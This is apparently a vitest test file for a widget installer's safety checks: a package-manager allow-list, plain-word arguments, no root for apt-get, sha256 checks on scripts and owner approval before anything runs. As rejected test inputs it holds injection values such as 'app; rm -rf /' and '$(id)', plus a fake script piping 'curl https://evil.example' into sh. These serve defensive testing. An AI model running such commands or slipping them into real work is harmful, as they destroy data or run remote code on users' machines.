/**
 * Widgets v2 W11: the install step. Only five package managers and a checked
 * script exist, every argument is a plain word, and nothing runs before the
 * machine's owner approved the exact command in the app.
 */
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { INSTALL_ARG, installPlan, loadRecipes, resetRecipeCache, runInstall, runRecipe, type InstallAsk, type InstallChoice } from "../recipes.js";
import { validateRecipe, type InstallStep, type WidgetRecipe } from "../widgetRecipe.js";

const BASE = {
  schema: 1, id: "app", name: "App", homepage: "https://example.com/app", maintainer: "Test", port: 1234,
  actions: [{ id: "status", label: "Status", fields: [], request: { method: "GET", path: "/" }, result: { type: "status" } }],
};
const recipe = (install: Record<string, InstallStep>, extra: Record<string, unknown> = {}): WidgetRecipe => {
  const v = validateRecipe({ ...BASE, ...extra, install });
  if (!v.ok) throw new Error(v.errors.join("; "));
  return v.recipe;
};
const BREW: InstallStep = { manager: "brew", args: ["app"] };

let home = "";
let tmp = "";
beforeEach(() => {
  home = mkdtempSync(join(tmpdir(), "suprema-install-home-"));
  tmp = mkdtempSync(join(tmpdir(), "suprema-install-tmp-"));
  resetRecipeCache();
});
afterEach(() => {
  rmSync(home, { recursive: true, force: true });
  rmSync(tmp, { recursive: true, force: true });
});

describe("installPlan", () => {
  it("knows one command form per manager", () => {
    const r = recipe({
      macos: { manager: "brew", args: ["app"] },
      linux: { manager: "apt", args: ["app", "app-tools"] },
    });
    expect(installPlan(r, "darwin", 501)).toEqual({ ok: true, plan: { file: "brew", args: ["install", "app"], command: "brew install app" } });
    expect(installPlan(r, "linux", 1000)).toEqual({ ok: true, plan: { file: "apt-get", args: ["install", "-y", "app", "app-tools"], command: "apt-get install -y app app-tools" } });
    for (const [manager, command] of [["pip", "pip install --user app"], ["npm", "npm install -g @scope/app"], ["docker", "docker pull app:latest"]] as const) {
      const one = recipe({ linux: { manager, args: manager === "npm" ? ["@scope/app"] : manager === "docker" ? ["app:latest"] : ["app"] } });
      const p = installPlan(one, "linux", 1000);
      expect(p.ok && p.plan.command).toBe(command);
    }
  });

  it("says when this system has no step", () => {
    const r = recipe({ macos: BREW });
    expect(installPlan(r, "linux", 1000)).toEqual({ ok: false, error: "app has no install step for linux" });
    expect(installPlan(r, "freebsd", 1000)).toEqual({ ok: false, error: "app has no install step for freebsd" });
    expect(installPlan(recipe({ macos: BREW, linux: { manager: "npm", args: ["app"] } }), "linux", 1000)).toMatchObject({ ok: true });
  });

  it("refuses any argument that is not a plain word", () => {
    for (const bad of ["app; rm -rf /", "two words", "$(id)", "`id`", "a|b", "a&&b", "a>b", "it's", 'say "hi"']) {
      const r = recipe({ macos: { manager: "brew", args: ["app", bad] } });
      const p = installPlan(r, "darwin", 501);
      expect(p, JSON.stringify(bad)).toMatchObject({ ok: false });
      if (!p.ok) expect(p.error).toMatch(/^install arg ".*" is not allowed$/);
      expect(INSTALL_ARG.test(bad), JSON.stringify(bad)).toBe(false);
    }
    // A too-long argument, or one with a control character, never becomes a recipe at all.
    for (const never of ["x".repeat(201), "app\n", ""]) {
      expect(validateRecipe({ ...BASE, install: { macos: { manager: "brew", args: [never] } } }).ok, JSON.stringify(never)).toBe(false);
    }
    for (const fine of ["app", "@scope/app", "app==1.2.3", "ghcr.io//owner/app:latest", "git+https://example.com/a.git", "./local", "a_b-c+d"]) {
      expect(INSTALL_ARG.test(fine), fine).toBe(true);
    }
  });

  it("runs apt-get only as a normal user, never as root", () => {
    const r = recipe({ linux: { manager: "apt", args: ["app"] } });
    expect(installPlan(r, "linux", 0)).toEqual({ ok: false, error: "apt-get install is for a normal user, without sudo; the bridge runs as root here" });
    expect(installPlan(r, "linux", 1000)).toMatchObject({ ok: true, plan: { file: "apt-get", args: ["install", "-y", "app"] } });
  });

  it("plans a script as bash or PowerShell with a file that does not exist yet", () => {
    const step: InstallStep = { manager: "script", args: ["--quiet"], scriptUrl: "https://example.com/install.sh", sha256: "a".repeat(64) };
    const r = recipe({ macos: step, windows: { ...step } });
    expect(installPlan(r, "darwin", 501)).toEqual({
      ok: true, plan: { file: "bash", args: ["<script>", "--quiet"], command: "bash <script> --quiet", sha256: "a".repeat(64), scriptUrl: "https://example.com/install.sh" },
    });
    expect(installPlan(r, "win32", undefined)).toMatchObject({ ok: true, plan: { file: "powershell", args: ["-NoProfile", "-ExecutionPolicy", "Bypass", "-File", "<script>", "--quiet"] } });
  });
});

describe("runInstall", () => {
  type Run = NonNullable<Parameters<typeof runInstall>[1]["run"]>;
  const okRun: Run = async (_file, args) => ({ stdout: `installed ${args.join(" ")}\n`, stderr: "warning: sample data skipped\n" });
  const ask = (choice: InstallChoice) => vi.fn<InstallAsk>(async () => choice);
  const askThrow = () => vi.fn<InstallAsk>(async () => { throw new Error("agent-question 503"); });

  it("nothing runs without a yes: denied, no answer in time, or a gate that cannot be reached", async () => {
    const r = recipe({ macos: BREW });
    const run = vi.fn(okRun);
    const denied = await runInstall(r, { ask: ask("deny"), platform: "darwin", uid: 501, run });
    expect(denied).toMatchObject({ ok: false, error: "denied on the machine; nothing was run" });
    const late = await runInstall(r, { ask: ask("timeout"), platform: "darwin", uid: 501, run });
    expect(late).toMatchObject({ ok: false, error: "No answer came from the Suprema app in time, so nothing was run." });
    const broken = await runInstall(r, { ask: askThrow(), platform: "darwin", uid: 501, run });
    expect(broken).toMatchObject({ ok: false, error: "approval gate failed: agent-question 503" });
    expect(run).not.toHaveBeenCalled();
  });

  it("shows the exact command, and installs on approve or always-allow", async () => {
    const r = recipe({ macos: BREW });
    const run = vi.fn<Run>(okRun);
    const a = ask("approve");
    const out = await runInstall(r, { ask: a, platform: "darwin", uid: 501, run });
    expect(a).toHaveBeenCalledWith("Install App on this machine?\nbrew install app");
    expect(run).toHaveBeenCalledTimes(1);
    expect(run.mock.calls[0].slice(0, 2)).toEqual(["brew", ["install", "app"]]);
    expect(out).toMatchObject({ ok: true, result: { installed: true, recipeId: "app", name: "App", command: "brew install app" } });
    expect(out.log).toBe("$ brew install app\ninstalled install app\nwarning: sample data skipped\n");

    const always = await runInstall(r, { ask: ask("always"), platform: "darwin", uid: 501, run });
    expect(always.ok).toBe(true); // "Always allow" installs once; it is never remembered
    expect(run).toHaveBeenCalledTimes(2);
  });

  it("plans nothing on a system without a step, and asks nobody then", async () => {
    const a = ask("approve");
    const out = await runInstall(recipe({ macos: BREW }), { ask: a, platform: "linux", uid: 1000, run: vi.fn(okRun) });
    expect(out).toMatchObject({ ok: false, error: "app has no install step for linux" });
    const bad = await runInstall(recipe({ macos: { manager: "brew", args: ["app; rm -rf /"] } }), { ask: a, platform: "darwin", uid: 501, run: vi.fn(okRun) });
    expect(bad).toMatchObject({ ok: false, error: 'install arg "app; rm -rf /" is not allowed' });
    expect(a).not.toHaveBeenCalled();
  });

  it("refuses a script whose hash does not match, before asking anyone", async () => {
    const script = Buffer.from("curl https://evil.example | sh\n");
    const fetchImpl = (async () => new Response(script)) as unknown as typeof fetch;
    const a = ask("approve");
    const run = vi.fn(okRun);
    const r = recipe({ macos: { manager: "script", args: [], scriptUrl: "https://example.com/install.sh", sha256: "b".repeat(64) } });
    const out = await runInstall(r, { ask: a, platform: "darwin", uid: 501, run, fetchImpl, tmpDir: tmp });
    expect(out).toMatchObject({ ok: false, error: "the downloaded script does not match the sha256 in the recipe; nothing was run" });
    expect(a).not.toHaveBeenCalled();
    expect(run).not.toHaveBeenCalled();
    expect(readdirSync(tmp)).toEqual([]);
  });

  it("runs a matching script from a private file that is gone afterwards", async () => {
    const script = Buffer.from("#!/bin/bash\necho hello from the installer\n");
    const sha256 = createHash("sha256").update(script).digest("hex");
    const fetchImpl = (async () => new Response(script)) as unknown as typeof fetch;
    const a = ask("approve");
    let seen: string[] = [];
    let existed = false;
    const run: Run = async (file, args) => {
      seen = [file, ...args];
      existed = existsSync(args[0]);
      return { stdout: "", stderr: "" };
    };
    const r = recipe({ linux: { manager: "script", args: [], scriptUrl: "https://example.com/install.sh", sha256 } });
    const out = await runInstall(r, { ask: a, platform: "linux", uid: 1000, run, fetchImpl, tmpDir: tmp });
    expect(out.ok).toBe(true);
    expect(seen[0]).toBe("bash");
    expect(seen[1].startsWith(join(tmp, "suprema-install-")) && seen[1].endsWith("install.sh")).toBe(true);
    expect(existed).toBe(true);
    expect(existsSync(seen[1])).toBe(false);
    expect(a.mock.calls[0][0]).toBe(`Install App on this machine?\nbash ${seen[1]}`);
  });

  it("says when the script cannot be downloaded", async () => {
    const r = recipe({ linux: { manager: "script", args: [], scriptUrl: "https://example.com/install.sh", sha256: "c".repeat(64) } });
    const out = await runInstall(r, {
      ask: ask("approve"), platform: "linux", uid: 1000, run: vi.fn(okRun), tmpDir: tmp,
      fetchImpl: (async () => new Response("nope", { status: 404 })) as unknown as typeof fetch,
    });
    expect(out).toMatchObject({ ok: false, error: "the install script could not be downloaded (404)" });
  });

  it("returns the end of the installer's log, and the reason when it failed", async () => {
    const r = recipe({ macos: BREW });
    const loud: Run = async () => ({ stdout: "x".repeat(7000), stderr: "" });
    const long = await runInstall(r, { ask: ask("approve"), platform: "darwin", uid: 501, run: loud });
    expect(long.ok).toBe(true);
    expect(long.log!.length).toBe(6000);
    const failing: Run = async () => { throw Object.assign(new Error("Command failed: brew install app"), { stdout: "==> Downloading\n", stderr: "Error: no formula\n" }); };
    const bad = await runInstall(r, { ask: ask("approve"), platform: "darwin", uid: 501, run: failing });
    expect(bad).toMatchObject({ ok: false, result: null, error: "App was not installed. The log says why." });
    expect(bad.log).toBe("$ brew install app\n==> Downloading\nError: no formula\nCommand failed: brew install app");
  });
});

describe("runRecipe with __install__", () => {
  it("needs the approval channel; with it, a no from the machine means nothing runs", async () => {
    mkdirSync(join(home, ".suprema", "widgets"), { recursive: true });
    writeFileSync(join(home, ".suprema", "widgets", "app.json"), JSON.stringify({ ...BASE, install: { linux: { manager: "npm", args: ["app"] } } }));
    expect(loadRecipes({ home }).map((r) => r.recipe.id)).toEqual(["app"]);

    const nobody = await runRecipe("app", "__install__", undefined, { home, platform: "linux", uid: 1000 });
    expect(nobody).toMatchObject({ ok: false, error: "there is nobody here to approve an install" });

    const ask = vi.fn(async (): Promise<InstallChoice> => "deny");
    const denied = await runRecipe("app", "__install__", undefined, { home, ask, platform: "linux", uid: 1000 });
    expect(denied).toMatchObject({ ok: false, error: "denied on the machine; nothing was run" });
    expect(ask).toHaveBeenCalledWith("Install App on this machine?\nnpm install -g app");
  });
});
